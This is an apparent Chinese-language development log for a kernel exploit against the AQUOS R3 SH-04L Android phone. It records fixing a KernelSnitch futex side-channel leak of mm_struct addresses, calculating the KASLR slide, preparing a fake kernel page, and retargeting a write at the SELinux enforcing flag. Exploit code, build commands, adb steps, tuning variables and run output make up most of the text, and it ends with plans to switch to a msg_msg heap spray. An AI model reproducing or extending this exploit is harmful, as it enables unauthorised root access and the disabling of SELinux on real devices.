# KernelSnitch 修复记录

> 设备：AQUOS R3 SH-04L (docomo) / SM8150 "Kars" / msm-4.14
> `4.14.190-perf #5 SMP PREEMPT Mon Apr 26 05:07:29 JST 2021`
> Android 11 / build `03.00.01` / SELinux Enforcing / uid 2000

本文记录 KernelSnitch（futex hash 侧信道泄漏 `mm_struct`）从
**「每次失败、命中率约 2.3%」** 修到 **「3/3 成功、`attempt=1`」** 的全过程。

---

## 0. TL;DR

| # | 位置 | 错的东西 | 正确的值 | 后果 |
|:--|:--|:--|:--|:--|
| 1 | `target.h` | 扫描窗口 `0xffffffc000000000..0xffffffc180000000`（6 GiB） | `..0xffffffffffffffff`（256 GiB） | **决定性**：真值 99% 在窗口外 |
| 2 | `common.h` | `MM_STRUCT_SZ 0x370` | `0x380` | `base` 偏 16 KiB，后续整页布局全错 |
| 3 | `kernelsnitch.h` | stride 表 `{0x3c0, 0x388, 0x380, 0x400}` | `{0x380}`（钉死） | 真值不在表里，靠巧合命中 |
| 4 | `main.c` | order 只试 `{3, 2}` | `{3, 2, 1, 0}`，order 作内层 | 网格相位漏掉 |
| 5 | `main.c` | KASLR 锚点 `0x198e8` | `0x3c94` | slide 永远拟合不出 |
| 6 | `main.c` | 页准备后把 `fake_*` 硬置 `0x1000` | 改成 `STACK_OWNER_ZERO` 可选 | owner 退回 `init_task` |
| 7 | `sendmsg_carrier.c` | `STACK_OWNER_ADDR` 无条件覆盖 `owner` | 页内 `fake_task` 优先 | `[550]` 失去可控性 |
| 8 | `main.c` | SELinux 写 `.bss` padding + 漏 slide | 真地址 + `kaslr_base` | 写中了也看不出来 |

修复后：

```
[*] KernelSnitch VALIDATED mm=ffffffdad15b9180 order=3 stride=0x380 hash=2048 (0.37s)
[*] leak-only: mm=0xffffffdad15b9180 slab_base=0xffffffdad15b8000 result=ok
```

---

## 1. 问题现象

修复前 `--stack-probe` / 完整 exploit 的固定表现：

```
[*] kernelsnitch: cpu_count=8 stride=0x370 order=3 collisions=4
[*] kernelsnitch: hash_size=2048 threads=8 futexes=32768
[*] baseline 9 ticks (f0=9 f1=10 pile=1693)          ← 碰撞检测是好的
[*] HIT accepted  (t=17648 vs base=9)                ← 侧信道有效
[-] KernelSnitch mm_struct leak failed
...
[!] stack write: no kernel page, aborting
```

关键信息：**碰撞搜索（时间侧信道）是有效的**，`HIT` 的 17648 ticks
对 baseline 的 9 ticks 是 1960 倍差距，不存在误判空间。
失败的只有 bruteforce（把候选 `mm` 值代入 `futex_hash()` 模型去对碰撞集合）。

也就是说：模型公式是对的、侧信道是对的，**喂给模型的候选地址集合是错的**。

---

## 2. 根因一：扫描窗口（决定性）

### 2.1 原来的假设

代码假设 `mm_struct` 落在 `PAGE_OFFSET` 附近 6 GiB 内：

```c
#define KERNELSNITCH_IDENTITY_START 0xffffffc000000000ULL
#define KERNELSNITCH_IDENTITY_END   0xffffffc180000000ULL  /* 6 GiB RAM */
```

### 2.2 实际的内核行为

`arch/arm64/include/asm/memory.h`（VA_BITS = 39，见 `.config` 的
`CONFIG_ARM64_VA_BITS_39=y`）：

```c
#define VA_START     (UL(0xffffffffffffffff) - (UL(1) << VA_BITS) + 1)
#define PAGE_OFFSET  (UL(0xffffffffffffffff) - (UL(1) << (VA_BITS - 1)) + 1)
```

代入 VA_BITS = 39：

```
VA_START    = 0xffffff8000000000     ← vmalloc / kernel image 区起点
PAGE_OFFSET = 0xffffffc000000000     ← linear map 起点
linear map  = [0xffffffc000000000, 0xffffffffffffffff]  = 256 GiB
```

（这同时解释了为什么实测 KASLR slide 能到 `0x1f6d800000` ≈ 125 GiB ——
kernel image 是在 256 GiB 的 `[VA_START, PAGE_OFFSET)` 区间里随机摆放的，
不是通常意义上几 MB 的 `KERNEL_IMAGE_SIZE`。）

### 2.3 memstart 随机化把 mm 推到任意位置

`arch/arm64/mm/init.c` 的 `arm64_memblock_init()`：

```c
if (IS_ENABLED(CONFIG_RANDOMIZE_BASE)) {
    extern u16 memstart_offset_seed;
    u64 range = linear_region_size -
                (bootloader_memory_limit - memblock_start_of_DRAM());

    if (memstart_offset_seed > 0 && range >= ARM64_MEMSTART_ALIGN) {
        range /= ARM64_MEMSTART_ALIGN;
        memstart_addr -= ARM64_MEMSTART_ALIGN *
                         ((range * memstart_offset_seed) >> 16);
    }
}
```

而地址换算（`memory.h`）：

```c
#define __phys_to_virt(x)  ((unsigned long)((x) - PHYS_OFFSET) | PAGE_OFFSET)
#define PHYS_OFFSET        ({ VM_BUG_ON(memstart_addr & 1); memstart_addr; })
```

`memstart_addr` 被**拉低**最多 `range ≈ 256 GiB - 6 GiB ≈ 250 GiB`，
于是 `x - PHYS_OFFSET` 整体变大，slab 对象（含 `mm_struct`）的虚拟地址
可以在 `[PAGE_OFFSET, PAGE_OFFSET + 256GiB)` 里**任意位置**。

`mm` 的落点只受 RAM 大小约束，不受 6 GiB 约束。

### 2.4 实测证据

修复后用 256 GiB 窗口，三次成功的 `mm`：

| run | `mm` | `mm - PAGE_OFFSET` |
|:--|:--|--:|
| 1 | `ffffffdad15b9180` | `0x1a` `d15b9180` ≈ **105 GiB** |
| 2 | `ffffffdadd019c00` | `0x1a` `dd019c00` ≈ **110 GiB** |
| 3 | `ffffffdad9ba1180` | `0x1a` `d9ba1180` ≈ **105 GiB** |

全部远超原来的 6 GiB 上界。

**6 GiB / 256 GiB ≈ 2.3%** —— 与"从来没成功过"完全吻合。

### 2.5 修复

```c
/* target.h */
#define KERNELSNITCH_IDENTITY_START 0xffffffc000000000ULL
#define KERNELSNITCH_IDENTITY_END   0xffffffffffffffffULL  /* 整个 linear map */
```

`END` 取 `0xffffffffffffffff` 而不是 `PAGE_OFFSET + 0x4000000000`，
因为后者在预处理期会 64 位溢出。

配套：`__run_bruteforce_pass()` 里 `identity_start + diff*(i+1)` 在最高一段
会回绕，需要 clamp：

```c
size_t raw_end = kernelsnitch_identity_start + ks->identity_diff*(i+1);
if (raw_end < kernelsnitch_identity_start)
    raw_end = (size_t)-1;
mm_leak_arg->range.end = raw_end;
```

`util.c` 的合理性检查同步放宽到 256 GiB：

```c
if ((leaked - (uintptr_t)P0_PAGE_OFFSET) >= (256ULL << 30)) { /* reject */ }
```

---

## 3. 根因二：对象步长是 `0x380`，不是 `0x370`

这是最隐蔽的一个 —— 因为它**有时能"成功"**，但结果是坏的。

### 3.1 `sizeof` 不等于 SLUB 的对象间距

`sizeof(struct mm_struct) = 0x370`（编译期探针实测），但 `mm_cachep` 创建时带
`SLAB_HWCACHE_ALIGN`（`kernel/fork.c`）：

```c
mm_cachep = kmem_cache_create("mm_struct",
        sizeof(struct mm_struct), ARCH_MIN_MMSTRUCT_ALIGN,
        SLAB_HWCACHE_ALIGN|SLAB_PANIC|SLAB_ACCOUNT, NULL);
```

arm64 的 cache line 是 **128** 字节，不是常见的 64：

```c
/* arch/arm64/include/asm/cache.h */
#define L1_CACHE_SHIFT  7
#define L1_CACHE_BYTES  (1 << L1_CACHE_SHIFT)      /* = 128 */
```

`mm/slub.c` 的 `calculate_sizes()`：

```c
size = ALIGN(size, s->align);     /* s->align = 128 for SLAB_HWCACHE_ALIGN */
s->size = size;
...
order = calculate_order(size, s->reserved);
```

所以：

```
object_size = 0x370
s->size     = ALIGN(0x370, 0x80) = 0x380     ← 这才是对象间距
```

### 3.2 为什么 `0x370` 也能"命中"

`0x370` 与 `0x380` 的公倍数为：

```
880 k = 896 m  →  55 k = 56 m  →  k = 56t, m = 55t
```

在单个 32 KiB slab（`order = 3`）内 `k` 最多到 36，所以**只有 `t = 0`**
能对上 —— 但那不是对象起点对齐，而是**因为外层 `slab_addr` 网格本身在换相位**：
当用 `order=2`（16 KiB）网格去扫一个真实的 `order=3`（32 KiB）slab 时，
`slab_addr = mm & ~0x3fff`，此时 `mm - slab_addr = 0x3700`，恰好是 `0x370` 的
16 倍 —— 数学巧合下命中了真实对象。

实测 RUN1 的 `mm = ffffffdaa9747700`：

```
相对 32 KiB 基址 0x...747700 - 0x...740000 = 0x7700 = 896 × 34   ✓ 真对象
相对 16 KiB 基址 0x...747700 - 0x...744000 = 0x3700 = 880 × 16   ✓ 扫到了
```

两条都成立，所以**泄漏"成功"了**。

### 3.3 真正致命的地方

`prepare_kernel_page()` 里：

```c
size_t slab_sz = PAGE_SIZE << ks->mm_slab_order;
uintptr_t base = leaked & ~(uintptr_t)(slab_sz - 1);
```

报告出来的 `order` 是**哪个网格碰巧命中**，不是真实 order。
RUN1 报 `order=2`，于是 `base = leaked & ~0x3fff`，而真实 slab 起点是
`leaked & ~0x7fff` —— **`base` 偏了 16 KiB**。

后续 `prepare_skb_payload(base, ...)` 把 `LOCK_OFF=0x1350`、`W0_OFF=0x2220`、
`FAKE_TASK_OFF=0x3200` 都按 `base` 摆放，全部错位一格。`RIGHT_OFF=0x4440`、
`LEFT_OFF=0x5550` 甚至落到页外。**这就是为什么每个建在这一页上的写操作都崩。**

### 3.4 修复

```c
/* common.h */
#define MM_STRUCT_SZ 0x380
#define MM_STRUCT_ALLOC_ALIGN 0x80
```

并把 bruteforce 的 stride 表钉成单一真值（`sizeof` 是编译期常量，不是猜测）：

```c
/* kernelsnitch.h */
if ((e = getenv("KS_STRIDE")) && *e) strides_v[0] = strtoull(e, NULL, 0);
else strides_v[0] = 0x380;   /* ALIGN(0x370, L1_CACHE_BYTES=128) */
```

同时加一道对齐自检，任何不是 128 字节对齐的候选直接丢掉：

```c
/* util.c */
if (leaked & (MM_STRUCT_ALLOC_ALIGN - 1)) { /* reject */ }
```

（`SLAB_HWCACHE_ALIGN` 保证每个对象 128 对齐；`0x370` 不是 128 的倍数，
所以这条自检能立即否掉"980 网格碰巧命中"带来的错值。）

---

## 4. 根因三：slab order 恒为 3

`calculate_order(0x380, 0)` 的推导（`mm/slub.c`）：

```
min_objects = 4 × (fls(nr_cpu_ids) + 1) = 4 × (4 + 1) = 20
max_objects = order_objects(slub_max_order=3, 0x380) = 32768 / 896 = 36
min_objects = min(20, 36) = 20

slab_order(size=0x380, min_objects=20, max_order=3, fract=16):
    order = max(0, get_order(20 × 896)) = max(0, 3) = 3
    order = 3: slab_size = 32768
               rem = 32768 % 896 = 512
               512 <= 32768 / 16 = 2048   →  命中，返回 3
```

所以 `order = 3`，`objs_per_slab = 36`（不是 `0x370` 时的 37）。

对应 `mm_objs_per_slab = ORDER3_SIZE / MM_STRUCT_SZ = 32768 / 896 = 36`。

实测三次全部报 `order=3`，且 `(mm - base) / 0x380` 分别是 5 / 8 / 5 ——
都在 `[0, 36)` 内且为整数，完全自洽。

修复后 `kernelsnitch_bruteforce()` 的遍历顺序改成 **order 作内层**，
这样哈希表大小一旦正确，第一个命中就是真实几何：

```c
for (hi … hashsizes {2048, 4096, 1024, 8192})
  for (oi … orders    {3, 2, 1, 0})
    for (si … strides   {0x380})
```

`util.c` 的几何检查也改成：stride 必须匹配（编译期常量）；order 以
**实测通过验证**的那个为准，不再强行要求等于编译期 `MM_ORDER`。

---

## 5. 连带修复（同类但独立）

### 5.1 KASLR slide 锚点

`fit_slide_self()` 原来只认一个 IP：

```c
const uint64_t mode_low21 = 0x998e8ULL;                    /* el0_svc_common+0x48 */
const uint64_t mode_link  = 0xffffff80080998e8ULL;
```

但 `--kstack-dump` 显示这台机器 perf 采样到的永远是 `el0_svc` 段：

```
[*] kstack raw ip=0xffffff9b05883c94 abi=2 size=280
```

`0xffffff9b05883c94 - 0x3c94 = 0xffffff9b05880000`，
`slide = 0x1afd800000`（2 MB 对齐 ✓）。

改成锚点表，`0x3c94` 优先、`0x198e8` 兜底，并把期望值由 `_text` 推导出来
（`_text` 自身低 21 位是 `0x80000`）：

```c
static const uint64_t anchors[] = { 0x3c94ULL, 0x198e8ULL };
const uint64_t text_image = 0xffffff8008080000ULL;
...
uint64_t want = (text_image + anchors[a]) & 0x1fffffULL;
uintptr_t link = (uintptr_t)(text_image + anchors[a]);
if ((hist[k].ip & 0x1fffff) == want && hist[k].c >= 4) {
    uintptr_t slide = hist[k].ip - link;
    if (slide % 0x200000 == 0) return slide;
}
```

### 5.2 页准备后把 `fake_*` 归零

`do_stack_write()` 曾经在 `prepare_good_kernel_page()` 成功后立刻：

```c
fake_lock = 0x1000;
fake_w0   = 0x1000;
fake_task = 0x1000;
fake_fops = 0x1000;
```

这是 `base` 还错着（`0x370` + 错 order）时期的保命 workaround：指向页内
`fake_task` 会解引用未映射地址然后 fault。代价是 owner 退回 `init_task`，
`rtmutex.c` 的 `[550]` 判定（`top_waiter != task_top_pi_waiter(task)`）
永远不成立。

现在 `base` 正确了，把这段收进开关：

```c
if (env_flag("STACK_OWNER_ZERO", 0)) {
    fake_lock = 0x1000;  fake_w0 = 0x1000;
    fake_task = 0x1000;  fake_fops = 0x1000;
}
```

### 5.3 `STACK_OWNER_ADDR` 抢走 owner

`use_self_owner()` 在 `prepare_kernel_page()` **之前**执行，所以它总是
`setenv("STACK_OWNER_ADDR", …)`；而 `sendmsg_carrier.c` 里这段是无条件覆盖：

```c
const char *oenv = getenv("STACK_OWNER_ADDR");
if (oenv && *oenv) owner = strtoull(oenv, NULL, 0);
```

结果页内 `fake_task` 被抛掉，owner 变成活的 `task_struct`，
`pi_waiters` 不可控。改成页对象优先 + 打印实际选择：

```c
if (oenv && *oenv && !(fake_task && fake_task != 0x1000))
    owner = (uintptr_t)strtoull(oenv, NULL, 0);
pr_info("stack carrier owner=%#zx (%s)\n", owner,
        (fake_task && fake_task != 0x1000) ? "in-page fake_task" : "fallback");
```

### 5.4 SELinux 写目标

两处错误叠在一起，导致"写成功了也看不出来"：

**一是靶子本身是空的。** `run_shell()` 里写的是：

```c
chain_in_child(1, kaslr_base + 0x31b6000);   /* selinux_state 之后的 .bss padding */
```

这是写原语验证阶段用的占位靶，从未替换成真实地址。

**二是即使换成真地址，也漏了 slide。** `SH04L_SYM()` 给的是**镜像地址**
（编译期 `_text` + offset），真正要写的是镜像 + slide：

```c
/* 错：与 KASLR 无关，每次开机都写 0xffffff800a8a1b08 */
uintptr_t selinux_target = (uintptr_t)SELINUX_ENFORCING;

/* 对 */
uintptr_t selinux_target =
    kaslr_base + ((uintptr_t)SELINUX_ENFORCING - (uintptr_t)KIMAGE_TEXT_BASE);
```

修正后：

```
[*] slide=0x1afd800000 kaslr_base=0xffffff9b05880000
[*]       target=0xffffff9b080a1b08 (kaslr_base+0x2821b08)
```

`0x2821b08 = selinux_enforcing(0x2822308) - SH04L_IMAGE_DELTA(0x800)` ✓

---

## 6. 验证结果

### 6.1 `--leak-only`（只做 mm 泄漏，不触发 PI、不写内核，可重复跑）

```
##### RUN 1
[*] KernelSnitch VALIDATED mm=ffffffdad15b9180 order=3 stride=0x380 hash=2048 (0.37s)
[*] leak-only: mm=0xffffffdad15b9180 slab_base=0xffffffdad15b8000 result=ok
##### RUN 2
[*] KernelSnitch VALIDATED mm=ffffffdadd019c00 order=3 stride=0x380 hash=2048 (0.41s)
[*] leak-only: mm=0xffffffdadd019c00 slab_base=0xffffffdadd018000 result=ok
##### RUN 3
[*] KernelSnitch VALIDATED mm=ffffffdad9ba1180 order=3 stride=0x380 hash=2048 (0.32s)
[*] leak-only: mm=0xffffffdad9ba1180 slab_base=0xffffffdad9ba0000 result=ok
```

| run | `mm` | `slab_base` | `(mm − base) / 0x380` |
|:--|:--|:--|--:|
| 1 | `ffffffdad15b9180` | `ffffffdad15b8000` | 5 |
| 2 | `ffffffdadd019c00` | `ffffffdadd018000` | 8 |
| 3 | `ffffffdad9ba1180` | `ffffffdad9ba0000` | 5 |

三次全部 `attempt=1`（无需 retry），`order` 恒定 3，偏移全部整除。

### 6.2 完整 exploit 到写原语

```
[*] slide=0x1afd800000 kaslr_base=0xffffff9b05880000
[*] KernelSnitch VALIDATED mm=ffffffdaccba5b00 order=3 stride=0x380 hash=2048 (0.36s)
[*] prepare_kernel_page ok attempt=1
[*] stack write: target=0xffffff9b080a1b08 (kaslr_base+0x2821b08) zero=1
[*] stack write: page_base=0xffffffdaccba0000 lock=…1350 w0=…2220 task=…3200 fops=…1000
[*] stack carrier owner=0xffffffdaccba3200 (in-page fake_task)
[*] carrier: waited consumer_calls=1 spins=6644261
[*] consumer sched_setattr(tid=9466 nice=19) ret=0 errno=0
[-] enforce=1, retrying
```

设备**不崩**，SELinux 保持 Enforcing —— 即"链走完了但没有落地写"。

---

## 7. 仍然存在的障碍：写原语走 `sched_setattr` 是死路

拿到页之后继续往下推，读完整条 `rtmutex.c` 可以证明 `sched_setattr` 这条路
有三堵互相排斥的墙。

### 墙 1：`p->pi_blocked_on == NULL`

```c
static void rt_mutex_adjust_pi(struct task_struct *task)
{
    waiter = task->pi_blocked_on;
    if (!waiter || (waiter->prio == task->prio && !dl_prio(task->prio))) {
        return;                       /* ← 链从未启动 */
    }
    ...
    rt_mutex_adjust_prio_chain(task, RT_MUTEX_MIN_CHAINWALK, NULL, NULL, task);
}
```

`consumer_thread()` 用 `sched_setattr(waiter_tid, 19)` 触发，而 `waiter_tid`
那个线程阻塞在 **sendmsg**（`iov[0]` 塞满 socket）。sendmsg 不走 rt_mutex，
`pi_blocked_on` 是 NULL。`ret = 0` 只代表"什么都没做"。

### 墙 2：`requeue` 被清成 false

`CONFIG_DEBUG_RT_MUTEXES` 未开启时，`debug_rt_mutex_detect_deadlock()` 恒返回
**true**（死锁检测常开），于是：

```c
if (rt_mutex_waiter_equal(waiter, task_to_waiter(task))) {
    if (!detect_deadlock)
        goto out_unlock_pi;
    else
        requeue = false;              /* ← 走纯死锁检测 */
}
...
if (!requeue) {                       /* [7]/[11] 全部跳过，没有任何 rb_erase */
    raw_spin_unlock(&task->pi_lock);
    ...
}
```

`waiter->prio`（我们填的 `STACK_PRIO`，默认 0）和 `task->rt_waiter.prio`
（`task_struct` 零初始化，0）相等，`dl_prio(0)` 为假，`rt_mutex_waiter_equal`
返回 true。用 `STACK_PRIO=1` 可以绕过这一条（已验证），但不能解决墙 1。

### 墙 3：结构矛盾

唯一让 `pi_blocked_on` 非空的入口是 `FUTEX_LOCK_PI`——
`owner_thread()` 正是这么阻塞的（`TRIGGER_OWNER=1` 可以把 target 指过去）。

但一旦那个线程阻塞在 futex 上，它的 `rt_waiter` 就固定在 `futex_lock_pi`
自己的栈帧里，**同一线程此刻无法再发 sendmsg 去覆盖这个栈**。
而 `msg_name` 落在 `T-0x168`，真实 waiter 在 `T-0x190`：

```
T-0x168  address[0]   = waiter->pi_tree.rb_left     ← msg_name 可达
T-0x160  address[8]   = waiter->task                ← 可达
T-0x158  address[16]  = waiter->lock                ← 可达
T-0x178  iov[7].base  = waiter->pi_tree.__rb_parent_color  ← 由 iovstack 控制
T-0x190  iov[5].len   = waiter->tree_entry.rb_node
```

`waiter->lock` 虽然可达，但 `waiter->tree_entry` / `pi_tree` 的相位让
`[7] rt_mutex_dequeue()` 与 `[11] rt_mutex_dequeue_pi()` 只能命中其中一个。

**能控制栈的时候没有 futex waiter；有 futex waiter 的时候控制不了栈。**

### 结论

KernelSnitch 这一环已经闭合 —— `mm` 和 `slab_base` 都能稳定拿到，
`prepare_kernel_page()` 一次成功，页内 `fake_task` / `fake_lock` / `fake_w0`
布局正确。**剩下的是"如何触发 `rb_erase`"，与 KernelSnitch 无关**，
应当换路线（`msg_msg` 堆喷）而不是继续在这条链上加补丁。

另：`NAMELEN` 的实验记录一并留在这里，避免后人重复踩：

| `SMC_NAMELEN` | 现象 | 解释 |
|--:|:--|:--|
| 32（默认） | `calls=1`，链正常 | 只覆盖到 `waiter->deadline` |
| 96 | `calls=0`，载体失效 | `T-0x140` 起是 `___sys_sendmsg` 自己的 `msg_sys` / iovec 记账区 |

---

## 8. 复现

### 8.1 构建

```bash
CC=~/android-ndk/android-ndk-r25c/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android30-clang

$CC -O2 -Wall -Wno-unused-parameter -Wno-sign-compare -Wno-unused-function \
  -Isrc/core -Isrc/devices \
  -DTARGET_CONFIG_H=\"sh04l/target.h\" \
  -DUSE_SENDMSG_CARRIER=1 \
  -fPIE -pie -pthread \
  src/core/main.c src/core/util.c src/core/slide.c src/core/fops.c \
  src/core/pipe_physrw.c src/core/root.c src/core/miniadb.c \
  src/core/umh_root.c src/core/sendmsg_carrier.c \
  src/core/kstack.c src/core/slide_kgsl.c \
  -o ghostlock
```

> `kstack.c` 和 `slide_kgsl.c` 必须显式列出 —— 上游 `Makefile` 的 `SRCS`
> 里没有它们，漏掉会链接失败或者静默退回 `select()` 载体。

> `-DUSE_SENDMSG_CARRIER=1` 必须加。漏掉的症状是静默走 `pselect` 载体，
> 而 `pselect` 在 SH-04L 上不通。

### 8.2 只验证泄漏（安全，不触发 PI、不写内核）

```bash
adb push ghostlock /data/local/tmp/ && adb shell chmod 755 /data/local/tmp/ghostlock
adb shell 'cd /data/local/tmp && ./ghostlock --leak-only'
```

期望：

```
[*] KernelSnitch VALIDATED mm=… order=3 stride=0x380 hash=2048 (0.3~0.5s)
[*] leak-only: mm=… slab_base=… result=ok
```

### 8.3 调参用的环境变量

| 变量 | 默认 | 作用 |
|:--|:--|:--|
| `KS_STRIDE` | `0x380` | 强制单一对象步长 |
| `KS_ORDER` | 遍历 `3,2,1,0` | 强制单一 slab order |
| `KS_HASH` | 遍历 `2048,4096,1024,8192` | 强制单一 futex 哈希表大小 |
| `KS_FAKEMM` | — | 注入假 mm，测试验证器是否会被骗 |
| `DENSE_SCAN` | off | 走 `kernelsnitch_dense_bruteforce()` |
| `DENSE_BASE` / `DENSE_SPAN` / `DENSE_HASH` | — | dense 模式的窗口与哈希 |
| `IMAGE_DELTA` | `0` | SH-04L 用 `-0x800`（见 `target.h`） |
| `STACK_OWNER_ZERO` | off | 恢复"owner 退回 `init_task`"的旧行为 |
| `STACK_PRIO` | `0` | `waiter->prio`，绕过 `rt_mutex_waiter_equal` |
| `SMC_NAMELEN` | `32` | `msg_name` 拷贝长度，**不要超过 32** |
| `KASLR_SLIDE` | — | 手动指定 slide（`--selinux-write` 用） |

---

## 9. 关键代码改动汇总

```
src/devices/sh04l/target.h        KERNELSNITCH_IDENTITY_END  → 0xffffffffffffffff
src/core/common.h                 MM_STRUCT_SZ 0x370 → 0x380（+ ALLOC_ALIGN 0x80）
src/core/kernelsnitch/kernelsnitch.h
                                  stride 表钉死 0x380；order 内层遍历；
                                  扫描范围溢出 clamp；每个组合打印耗时
src/core/util.c                   sanity 上限 16 GiB → 256 GiB；
                                  加 128 字节对齐自检；
                                  order 以实测为准而非编译期常量
src/core/main.c                   fit_slide_self 锚点 0x198e8 → 0x3c94；
                                  fake_* 归零收进 STACK_OWNER_ZERO；
                                  SELinux 写目标 padding → 真地址 + slide
src/core/sendmsg_carrier.c        owner 选择：页内 fake_task 优先；
                                  namelen 注释修正（保持 32）
```

---

## 附：时间线

| 阶段 | 结论 |
|:--|:--|
| 读 `hash_futex()` / `get_futex_key()` / `futex_init()` | 侧信道模型与 4.14 完全一致，公式没问题 |
| 量 `arch/arm64` 的 VA 布局 | `PAGE_OFFSET = 0xffffffc000000000`，linear map 256 GiB |
| 量 `arm64_memblock_init()` | `memstart` 随机化 → slab 可到任意位置 |
| 量 `L1_CACHE_BYTES` | **128**，`ALIGN(0x370,128) = 0x380` |
| 量 `calculate_order(0x380)` | order = 3，`objs_per_slab = 36` |
| 上机验证 | 3/3 成功，`attempt=1`，偏移整除 |
| 继续推写原语 | 三堵墙，转 `msg_msg` 路线 |
